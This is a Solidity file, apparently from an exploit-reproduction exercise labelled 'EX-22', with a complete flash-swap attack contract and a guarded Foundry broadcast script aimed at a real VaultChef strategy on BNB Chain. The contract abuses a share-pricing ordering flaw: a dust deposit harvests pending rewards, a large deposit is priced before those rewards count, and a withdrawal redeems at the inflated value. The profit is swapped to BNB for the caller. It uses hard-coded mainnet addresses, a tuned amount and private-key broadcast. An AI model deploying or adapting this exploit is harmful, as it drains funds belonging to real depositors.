// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.20;

interface Vm {
    function startBroadcast() external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envString(string calldata name) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function toString(uint256 value) external pure returns (string memory);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IVaultChef {
    function deposit(uint256 pid, uint256 amount) external;
    function withdraw(uint256 pid, uint256 amount) external;
    function poolInfo(uint256 pid) external view returns (address want, uint256 allocPoint, uint256 lastRewardBlock, uint256 accRewardsPerShare, address strat);
}

interface IStrategy {
    function wantLockedTotal() external view returns (uint256);
    function sharesTotal() external view returns (uint256);
    function paused() external view returns (bool);
    function owner() external view returns (address);
}

interface IMasterChef {
    function pendingEgg(uint256 pid, address user) external view returns (uint256);
}

interface IUniV2Pair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouterV1 {
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory amounts);
}

/// @title GooseAttack — strategy share-pricing ordering exploit for EX-22.
/// @notice Atomic flash-swap -> two VaultChef deposits (dust trigger + remainder) -> one withdraw -> flash repay -> swap profit to BNB to owner.
contract GooseAttack {
    address public constant EGG = 0xF952Fc3ca7325Cc27D15885d37117676d25BfdA6;
    address public constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address public constant VAULT = 0x3F648151f5D591718327aA27d2EE25edF1b435D8;
    address public constant PAIR = 0xd1B59D11316E87C3a0A069E80F590BA35cD8D8D3; // Pancake V1 WBNB/EGG (token1 = EGG, 0.2% fee)
    address public constant ROUTER = 0x05fF2B0DB69458A0750badebc4f9e13aDd608C7F; // Pancake V1 router
    uint256 public constant DUST_DEPOSIT = 1e12; // 0.000001 EGG, enough for >0 shares
    address public immutable owner;
    uint256 public lastBorrowed;
    uint256 public lastRepay;
    uint256 public lastProfitEgg;
    uint256 public lastBnbOut;

    event AttackResult(uint256 borrowedEgg, uint256 repaidEgg, uint256 profitEgg, uint256 bnbOut, address indexed owner);

    constructor() {
        owner = msg.sender;
    }

    function attack(uint256 amount, uint256 minBnbOut) external returns (uint256 bnbOut) {
        require(msg.sender == owner, "only owner");
        require(amount > DUST_DEPOSIT, "amount too small");
        IERC20(EGG).approve(VAULT, type(uint256).max);
        IUniV2Pair(PAIR).swap(0, amount, address(this), hex"01");
        uint256 profit = IERC20(EGG).balanceOf(address(this));
        require(profit > 0, "no profit");
        address[] memory path = new address[](2);
        path[0] = EGG;
        path[1] = WBNB;
        IERC20(EGG).approve(ROUTER, profit);
        uint256 bnbBefore = owner.balance;
        IRouterV1(ROUTER).swapExactTokensForETH(profit, minBnbOut, path, owner, block.timestamp);
        bnbOut = owner.balance - bnbBefore;
        lastProfitEgg = profit;
        lastBnbOut = bnbOut;
        emit AttackResult(lastBorrowed, lastRepay, profit, bnbOut, owner);
    }

    function pancakeCall(address, uint256 amount0, uint256 amount1, bytes calldata data) external {
        require(msg.sender == PAIR, "only pair");
        require(data.length > 0 && amount0 == 0, "bad callback");
        lastBorrowed = amount1;
        // 1) Dust deposit triggers MasterChef harvest of pending EGG into strategy as idle EGG.
        IVaultChef(VAULT).deposit(60, DUST_DEPOSIT);
        // 2) Deposit the rest: shares are priced against wantLockedTotal BEFORE _farm() folds idle rewards in.
        IVaultChef(VAULT).deposit(60, amount1 - DUST_DEPOSIT);
        // 3) Single withdrawal redeems at the now-higher wantLockedTotal.
        IVaultChef(VAULT).withdraw(60, type(uint256).max);
        uint256 bal = IERC20(EGG).balanceOf(address(this));
        // Pancake V1 pair fee = 0.2%: repay = ceil(A * 1000 / 998).
        uint256 owed = (amount1 * 1000 + 997) / 998;
        lastRepay = owed;
        require(bal >= owed, "cannot repay flash swap");
        IERC20(EGG).transfer(PAIR, owed);
    }
}

/// @notice Guarded broadcast script for EX-22.
/// Run without --broadcast for a full simulation; with --broadcast only after all gates pass.
contract GooseAttackScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant EGG = 0xF952Fc3ca7325Cc27D15885d37117676d25BfdA6;
    address constant VAULT = 0x3F648151f5D591718327aA27d2EE25edF1b435D8;
    address constant STRAT = 0x09806632AAbc99ae43a8644f336F38f9F559B26B;
    address constant MC = 0xe70E9185F5ea7Ba3C5d63705784D8563017f2E57;
    address constant PAIR = 0xd1B59D11316E87C3a0A069E80F590BA35cD8D8D3;
    uint256 constant CHAIN_ID = 56;
    uint256 constant MIN_PENDING_EGG = 60_000e18;
    uint256 constant ATTACK_AMOUNT = 6_319_664_561_920_243_505_149_706; // optimized for pinned block 140736220
    uint256 constant MIN_BNB_OUT = 0.0166 ether; // ~90% of expected 0.01851 BNB out

    event Preflight(uint256 chainId, uint256 blockNumber, uint256 pendingEgg, uint256 wantLockedTotal, uint256 sharesTotal, uint256 pairEggReserve, uint256 attackAmount, uint256 expectedMinBnbOut);


    function _parseKey(string memory s) internal pure returns (uint256 v) {
        bytes memory b = bytes(s);
        if (b.length == 0) return 0;
        uint256 i = 0;
        if (b.length >= 2 && b[0] == "0" && (b[1] == "x" || b[1] == "X")) i = 2;
        require(b.length > i && b.length - i <= 64, "bad key length");
        for (; i < b.length; i++) {
            uint8 c = uint8(b[i]);
            uint8 d;
            if (c >= 48 && c <= 57) d = c - 48;
            else if (c >= 97 && c <= 102) d = c - 87;
            else if (c >= 65 && c <= 70) d = c - 55;
            else revert("bad hex key");
            v = v * 16 + d;
        }
    }
    function run() external returns (uint256 bnbOut) {
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL required");
        require(block.chainid == CHAIN_ID, "wrong chain id");

        (address want, , , , address strat) = IVaultChef(VAULT).poolInfo(60);
        require(want == EGG, "pool60 want changed");
        require(strat == STRAT, "pool60 strat changed");
        require(!IStrategy(STRAT).paused(), "strategy paused");
        require(IStrategy(STRAT).owner() == VAULT, "strategy owner changed");
        uint256 pending = IMasterChef(MC).pendingEgg(25, STRAT);
        require(pending >= MIN_PENDING_EGG, "pendingEgg below gate");
        uint256 W = IStrategy(STRAT).wantLockedTotal();
        uint256 S = IStrategy(STRAT).sharesTotal();
        (, uint112 eggReserve, ) = IUniV2Pair(PAIR).getReserves();
        require(uint256(eggReserve) > ATTACK_AMOUNT, "pair EGG reserve too low");

        emit Preflight(block.chainid, block.number, pending, W, S, uint256(eggReserve), ATTACK_AMOUNT, MIN_BNB_OUT);

        uint256 pk = _parseKey(vm.envOr("PRIVATE_KEY", string("0")));
        if (pk == 0) {
            vm.startBroadcast();
        } else {
            vm.startBroadcast(pk);
        }
        GooseAttack attackContract = new GooseAttack();
        bnbOut = attackContract.attack(ATTACK_AMOUNT, MIN_BNB_OUT);
        vm.stopBroadcast();

        require(bnbOut >= MIN_BNB_OUT, "bnbOut below minimum");
    }
}
